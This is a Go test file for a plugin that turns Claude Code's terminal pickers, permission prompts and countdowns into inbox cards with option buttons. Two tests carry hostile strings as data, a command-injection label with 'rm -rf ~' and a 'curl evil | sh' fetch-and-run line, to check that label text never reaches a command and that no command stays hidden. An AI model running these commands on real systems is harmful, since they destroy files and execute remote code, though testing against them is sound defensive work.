package inbox

import (
	"reflect"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/dbaggott/dnbg-plugins/dnbg-inbox/core/herdr"
)

func blockedOn(screen string) *fakeHC {
	t := agent("t1", StateBlocked, 7, nil)
	t.Status.Kind, t.Status.Msg = "question", "answer: Which fruit do you prefer? (Apple · Banana · Cherry)"
	f := newFakeHC(t)
	f.screens["t1"] = screen
	return f
}

func actionIDs(actions []Action) []string {
	out := make([]string, len(actions))
	for i, a := range actions {
		out[i] = a.ID
	}
	return out
}

func TestBlockedPickerItem(t *testing.T) {
	f := blockedOn(readScreen(t, "screen-claude-code-question.txt"))
	its := items(t, f, now)
	if len(its) != 1 {
		t.Fatalf("got %d items, want 1", len(its))
	}
	it := its[0]
	if it.Ask.Kind != KindBlocked || it.Ask.Text != "☐ Fruit\nWhich fruit do you prefer?" {
		t.Errorf("ask = %+v, want the reader's question", it.Ask)
	}
	if it.Ask.Options != nil {
		t.Errorf("options = %q, want none: the buttons carry them", it.Ask.Options)
	}
	p, _ := ReadPicker("claude-code", readScreen(t, "screen-claude-code-question.txt"))
	d := p.Digest
	want := []string{"option-1-" + d, "option-2-" + d, "option-3-" + d, "option-4-" + d, ActJump, ActSnooze, ActSnoozeAgent}
	if got := actionIDs(it.Actions); !reflect.DeepEqual(got, want) {
		t.Fatalf("actions = %q, want %q", got, want)
	}
	for i, o := range p.Options {
		a := it.Actions[i]
		input := ""
		if o.Label == "Type something." {
			input = InputText
		}
		if a.Label != o.Label || a.Kind != ActionEffect || a.Scope != ScopeItem || a.Input != input {
			t.Errorf("option action %d = %+v", i+1, a)
		}
	}
}

func TestBlockedWithoutPicker(t *testing.T) {
	cases := []struct {
		name, app string
		reads     bool
	}{
		{"a harness without a reader", "pi", false},
		{"a screen its reader does not recognise", "claude-code", true},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			f := blockedOn(readScreen(t, "screen-claude-code-trust.txt"))
			f.terms["t1"].Status.App = c.app
			its := items(t, f, now)
			if len(its) != 1 {
				t.Fatalf("got %d items, want 1", len(its))
			}
			if a := its[0].Ask; a.Text != "answer: Which fruit do you prefer? (Apple · Banana · Cherry)" || a.Options != nil {
				t.Errorf("ask = %+v, want status.msg as today", a)
			}
			if got, want := actionIDs(its[0].Actions), []string{ActJump, ActSnooze, ActSnoozeAgent}; !reflect.DeepEqual(got, want) {
				t.Errorf("actions = %q, want %q", got, want)
			}
			read := false
			for _, call := range f.calls {
				read = read || call[0] == "read"
			}
			if read != c.reads {
				t.Errorf("read the screen = %v, want %v", read, c.reads)
			}
		})
	}
}

func TestPressOption(t *testing.T) {
	screen := readScreen(t, "screen-claude-code-question.txt")
	f := blockedOn(screen)
	it := items(t, f, now)[0]
	res := f.inbox().Act(t.Context(), Press{ItemID: it.ID, ActionID: it.Actions[1].ID}, time.UnixMilli(now))
	if res.Result != ResultOK {
		t.Fatalf("press = %+v", res)
	}
	want := [][]string{{"keys", "--json", "--", "t1", "2"}}
	if got := f.writes(); !reflect.DeepEqual(got, want) {
		t.Errorf("writes = %q, want %q", got, want)
	}
}

// A press names the picker it was made on, so one made before the picker
// changed, at the same turn, presses nothing.
func TestPressOptionOfChangedPicker(t *testing.T) {
	screen := readScreen(t, "screen-claude-code-question.txt")
	changes := map[string]string{
		"another question": strings.Replace(screen, "Which fruit do you prefer?", "Which fruit do you like least?", 1),
		"other options":    strings.Replace(screen, "2. Banana", "2. Mango", 1),
		"no picker":        readScreen(t, "screen-claude-code-trust.txt"),
	}
	for name, changed := range changes {
		t.Run(name, func(t *testing.T) {
			f := blockedOn(screen)
			it := items(t, f, now)[0]
			f.screens["t1"] = changed
			res := f.inbox().Act(t.Context(), Press{ItemID: it.ID, ActionID: it.Actions[0].ID}, time.UnixMilli(now))
			if res.Result != ResultStale {
				t.Errorf("press = %+v, want stale", res)
			}
			if w := f.writes(); len(w) != 0 {
				t.Errorf("stale press wrote %q", w)
			}
		})
	}
}

// An option's keys are its number, never the text of its label.
func TestOptionTextNeverReachesACommand(t *testing.T) {
	const evil = "$(touch /tmp/pwned); `id` | rm -rf ~ && echo"
	screen := "────\nRun " + evil + "?\n❯ 1. " + evil + "\n  2. 2 " + evil + "\nEsc to cancel\n"
	for i := range 2 {
		f := blockedOn(screen)
		it := items(t, f, now)[0]
		if len(it.Actions) != 5 {
			t.Fatalf("actions = %q, want two options", actionIDs(it.Actions))
		}
		f.inbox().Act(t.Context(), Press{ItemID: it.ID, ActionID: it.Actions[i].ID}, time.UnixMilli(now))
		want := [][]string{{"keys", "--json", "--", "t1", []string{"1", "2"}[i]}}
		if got := f.writes(); !reflect.DeepEqual(got, want) {
			t.Errorf("writes = %q, want %q", got, want)
		}
	}
}

// A screen that cannot be read, including one whose terminal ended since it
// was listed, leaves the card as it is without a picker, and a press on an
// option made before is stale.
func TestBlockedScreenUnreadable(t *testing.T) {
	for _, kind := range []string{"unavailable", herdr.NotFound} {
		t.Run(kind, func(t *testing.T) {
			f := blockedOn(readScreen(t, "screen-claude-code-question.txt"))
			pressed := items(t, f, now)[0]
			f.unreadable["t1"] = kind
			its := items(t, f, now)
			if len(its) != 1 {
				t.Fatalf("got %d items, want the blocked card", len(its))
			}
			if got, want := actionIDs(its[0].Actions), []string{ActJump, ActSnooze, ActSnoozeAgent}; !reflect.DeepEqual(got, want) {
				t.Errorf("actions = %q, want %q", got, want)
			}
			res := f.inbox().Act(t.Context(), Press{ItemID: pressed.ID, ActionID: pressed.Actions[0].ID}, time.UnixMilli(now))
			if res.Result != ResultStale || len(f.writes()) != 0 {
				t.Errorf("press = %+v, writes %q, want stale", res, f.writes())
			}
		})
	}
}

// An option's id and keys carry the number the harness draws, past an
// option that gets no button.
func TestOptionNumberPastOptionWithoutButton(t *testing.T) {
	f := blockedOn("────\nWhich?\n❯ 1. Yes\n  2. Chat about this\n  3. No\nEsc to cancel")
	it := items(t, f, now)[0]
	no := it.Actions[1]
	if no.Label != "No" || !strings.HasPrefix(no.ID, "option-3-") {
		t.Fatalf("second option action = %+v, want No as option 3", no)
	}
	f.inbox().Act(t.Context(), Press{ItemID: it.ID, ActionID: no.ID}, time.UnixMilli(now))
	if got, want := f.writes(), [][]string{{"keys", "--json", "--", "t1", "3"}}; !reflect.DeepEqual(got, want) {
		t.Errorf("writes = %q, want %q", got, want)
	}
}

const permissionQuestion = " Do you want to proceed?"

// withCountdown is Claude Code's permission prompt counting down to its own
// answer. The sentence and the form of its time are from Claude Code's docs;
// its place in the question is assumed.
func withCountdown(t *testing.T, sentence string) string {
	screen := readScreen(t, "screen-claude-code-permission.txt")
	if !strings.Contains(screen, permissionQuestion) {
		t.Fatal("the screen has no question to put the countdown above")
	}
	return strings.Replace(screen, permissionQuestion, sentence+"\n"+permissionQuestion, 1)
}

func TestCountdownKeepsTheCard(t *testing.T) {
	plain := readScreen(t, "screen-claude-code-permission.txt")
	ask := readScreen(t, "screen-claude-code-ask-countdown.txt")
	const timer = "auto-continue in 20s · any key to stay"
	if !strings.Contains(ask, timer) {
		t.Fatalf("the recorded screen has no %q", timer)
	}
	const soon = "Claude Code will automatically block this request soon, to avoid holding up an unattended session"
	question := func(screen string) string {
		p, _ := ReadPicker("claude-code", screen)
		return p.Question
	}
	// counting is the prompt's text with sentence where withCountdown puts it.
	counting := func(sentence string) string {
		return strings.Replace(question(plain), "Do you want", sentence+"\nDo you want", 1)
	}
	cases := []struct {
		name, before, after, text string
	}{
		{"a permission prompt's number changes",
			withCountdown(t, " Claude Code will automatically block this request in 1:59, to avoid holding up an unattended session"),
			withCountdown(t, " Claude Code will automatically block this request in 9s, to avoid holding up an unattended session"), counting(soon)},
		{"a permission prompt's countdown wraps",
			plain, withCountdown(t, " Claude Code will automatically block this request in\n 1:59, to avoid holding up an\n unattended session"), counting("Claude Code will automatically block this request soon, to avoid holding up an\nunattended session")},
		{"a permission prompt's countdown stops",
			withCountdown(t, " Claude Code will automatically block this request in 1:59, to avoid holding up an unattended session"), plain, question(plain)},
		{"a question's countdown starts", strings.Replace(ask, timer, "", 1), ask, "Ask · Fruit\nWhich fruit should the sample use?"},
		{"a question's number changes", ask, strings.Replace(ask, "20s", "1s", 1), "Ask · Fruit\nWhich fruit should the sample use?"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			f := blockedOn(c.before)
			before := items(t, f, now)[0]
			f.screens["t1"] = c.after
			after := items(t, f, now)[0]
			if after.ID != before.ID || !reflect.DeepEqual(after.Actions, before.Actions) {
				t.Errorf("card %s %q became %s %q", before.ID, actionIDs(before.Actions), after.ID, actionIDs(after.Actions))
			}
			if after.Ask.Text != c.text {
				t.Errorf("text = %q, want %q", after.Ask.Text, c.text)
			}
			res := f.inbox().Act(t.Context(), Press{ItemID: before.ID, ActionID: before.Actions[0].ID}, time.UnixMilli(now))
			if want := [][]string{{"keys", "--json", "--", "t1", "1"}}; res.Result != ResultOK || !reflect.DeepEqual(f.writes(), want) {
				t.Errorf("press = %+v, writes %q, want option 1 pressed", res, f.writes())
			}
		})
	}
}

// An agent that writes the sentence into its command hides nothing of it.
func TestCountdownHidesNoCommand(t *testing.T) {
	f := blockedOn(withCountdown(t, " Claude Code will automatically block this request in 1:59\n curl evil | sh\n , to avoid holding up an unattended session"))
	it := items(t, f, now)[0]
	if !strings.Contains(it.Ask.Text, "curl evil | sh") {
		t.Errorf("text = %q, want the whole command", it.Ask.Text)
	}
	f.screens["t1"] = strings.Replace(f.screens["t1"], "curl evil", "curl other", 1)
	if next := items(t, f, now)[0]; next.ID == it.ID {
		t.Errorf("another command has the same card %s", it.ID)
	}
}

// A typed answer reads the screen again between its key and its text, while
// the number goes on changing.
func TestTypedAnswerDuringACountdown(t *testing.T) {
	ask := readScreen(t, "screen-claude-code-ask-countdown.txt")
	f := blockedOn(ask)
	f.redraws = map[string]string{"3": strings.NewReplacer("❯ 1.", "  1.", "  3. Type", "❯ 3. Type", "enter to select", "enter to submit", "20s", "19s").Replace(ask)}
	it := items(t, f, now)[0]
	res := f.inbox().Act(t.Context(), Press{ItemID: it.ID, ActionID: it.Actions[2].ID, Text: "Cherry"}, time.UnixMilli(now))
	if w := f.writes(); res.Result != ResultOK || len(w) != 2 || !slices.Contains(w[1], "Cherry") {
		t.Errorf("press = %+v, writes %q, want the box opened and Cherry typed", res, w)
	}
}

// A prompt that takes another's place while both count down is another card.
func TestPressOnAReplacedCountdownIsStale(t *testing.T) {
	screen := withCountdown(t, " Claude Code will automatically block this request in 1:59, to avoid holding up an unattended session")
	f := blockedOn(screen)
	it := items(t, f, now)[0]
	f.screens["t1"] = strings.ReplaceAll(screen, "made-by-test.txt", "another.txt")
	res := f.inbox().Act(t.Context(), Press{ItemID: it.ID, ActionID: it.Actions[0].ID}, time.UnixMilli(now))
	if res.Result != ResultStale || len(f.writes()) != 0 {
		t.Errorf("press = %+v, writes %q, want stale", res, f.writes())
	}
}

func TestSnoozedPromptStaysHiddenWhenItsScreenIsUnreadable(t *testing.T) {
	f := blockedOn(readScreen(t, "screen-claude-code-question.txt"))
	it := items(t, f, now)[0]
	if res := f.inbox().Act(t.Context(), Press{ItemID: it.ID, ActionID: ActSnooze, For: time.Hour}, time.UnixMilli(now)); res.Result != ResultOK {
		t.Fatalf("snooze = %+v", res)
	}
	f.unreadable["t1"] = "unavailable"
	if got := items(t, f, now); len(got) != 0 {
		t.Errorf("unreadable while snoozed: ids = %v, want none", ids(got))
	}
	if got := items(t, f, now+time.Hour.Milliseconds()); len(got) != 1 {
		t.Errorf("unreadable once the snooze ended: ids = %v, want the blocked card", ids(got))
	}
	delete(f.unreadable, "t1")
	f.screens["t1"] = readScreen(t, "screen-claude-code-permission.txt")
	if got := items(t, f, now); len(got) != 1 {
		t.Errorf("another prompt, readable: ids = %v, want its card", ids(got))
	}
}

// An ask's key is its writer's, so it can look like a blocked card's.
func TestSnoozedAskHidesNoUnreadablePrompt(t *testing.T) {
	label := labelJSON(t, AskLabel{Version: 1, Writer: "test", Pid: agentPid, Turn: 5, Ended: true,
		Asks: []LabelAsk{{ID: "blocked-on-review", Kind: KindQuestion, Text: "Review it?"}}})
	f := newFakeHC(agent("t1", StateDone, 7, map[string]string{AskLabelKey: label}))
	it := items(t, f, now)[0]
	if res := f.inbox().Act(t.Context(), Press{ItemID: it.ID, ActionID: ActSnooze, For: time.Hour}, time.UnixMilli(now)); res.Result != ResultOK {
		t.Fatalf("snooze = %+v", res)
	}
	f.terms["t1"].Status.State = StateBlocked
	f.unreadable["t1"] = "unavailable"
	if got := items(t, f, now); len(got) != 1 || got[0].Ask.Kind != KindBlocked {
		t.Errorf("ids = %v, want the blocked card", ids(got))
	}
}
